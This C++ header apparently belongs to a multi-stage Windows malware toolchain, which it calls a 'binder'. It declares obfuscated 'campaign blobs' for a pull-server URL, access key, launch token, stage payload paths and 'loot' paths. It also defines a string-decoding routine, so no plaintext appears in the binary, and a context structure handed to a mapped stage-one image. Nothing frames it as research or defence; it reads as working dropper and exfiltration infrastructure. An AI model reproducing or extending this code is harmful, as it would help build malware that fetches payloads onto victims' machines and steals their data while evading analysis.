#pragma once

// binder_strings.h — the binder's encoded campaign blobs + decoder.
//
// Same StreamKey family as the chain (src/common/rbh_common.h), so
// tools/set_strings.py rewrites these slots in place at fixed width during
// each rotation / binder build. Nothing plaintext in the binary.

#include <windows.h>

// StageContext — MUST mirror src/common/rbh_common.h exactly: the binder
// writes this structure into the mapped stage image's DOS slot and stage 1
// reads it back with its own definition. Layout drift = corrupted handoff.
#include <stddef.h>

// Loot-path blobs (defined in binder_strings.cpp, baked by set_strings.py).
extern const BYTE kBinderLootPath[64];
// Decoy artifact on the pull server (fetch mode - no document in the PE).
extern const BYTE kBinderDecoyPath[256];
extern const BYTE kBinderLootHelperPath[82];

typedef struct BinderStageContext {
    WCHAR baseUrl[256];
    WCHAR pullKey[128];
    WCHAR launchToken[64];
    WCHAR buildId[64];
    WCHAR stage1Path[192];
    WCHAR stage2Path[192];
    WCHAR hostPath[192];
    WCHAR dllPath[192];
    DWORD volumeSerial;
    WCHAR systemDrive[4];
    DWORD flags;
    int   canInstall;
    const BYTE* stage1Pe;
    unsigned long long stage1PeSize;
    // Mirror StageContext (rbh_common.h): optional loot-pipe paths, appended
    // at the end on both sides so the handoff layout stays in sync.
    WCHAR lootPath[192];
    WCHAR lootHelperPath[192];
} BinderStageContext;

namespace binder {

inline BYTE streamKey(size_t index) {
    constexpr BYTE seed = 0x37;
    return static_cast<BYTE>(seed & (seed + ((index * 7u + (index >> 2u)) & 0x0Fu)));
}

inline void streamDecodeWide(const BYTE* encoded, size_t byteCount, WCHAR* out, size_t outChars) {
    if (!encoded || !out || outChars * sizeof(WCHAR) < byteCount + sizeof(WCHAR)) return;
    auto* raw = reinterpret_cast<BYTE*>(out);
    for (size_t i = 0; i < byteCount; ++i) {
        raw[i] = static_cast<BYTE>(encoded[i] - streamKey(i));
    }
    bool printable = true;
    for (size_t i = 0; i < byteCount; i += sizeof(WCHAR)) {
        const WCHAR c = static_cast<WCHAR>(raw[i] | (raw[i + 1] << 8));
        if (c != L'\0' && (c < 0x20 || c > 0x7E)) { printable = false; break; }
    }
    if (!printable) {
        for (size_t i = 0; i < byteCount; ++i) {
            raw[i] = static_cast<BYTE>(encoded[i] ^ 0x5A);
        }
    }
    out[byteCount / sizeof(WCHAR)] = L'\0';
}

}  // namespace binder

// --- encoded blobs (rewritten in place by tools/set_strings.py) --------------

// Pull server base, e.g. http://203.0.113.7:10013
extern const BYTE kBinderBaseUrl[64];
// X-RBH-Key value for every pull.
extern const BYTE kBinderPullKey[24];
// Daily launch token from the manifest (14 chars).
extern const BYTE kBinderLaunchToken[28];
// Manifest-relative artifact paths for the current build.
extern const BYTE kBinderStage1Path[64];
extern const BYTE kBinderStage2Path[64];
extern const BYTE kBinderHostPath[64];
extern const BYTE kBinderDllPath[64];
// Current build id, e.g. rbh-20261204-2038.
extern const BYTE kBinderBuildId[40];
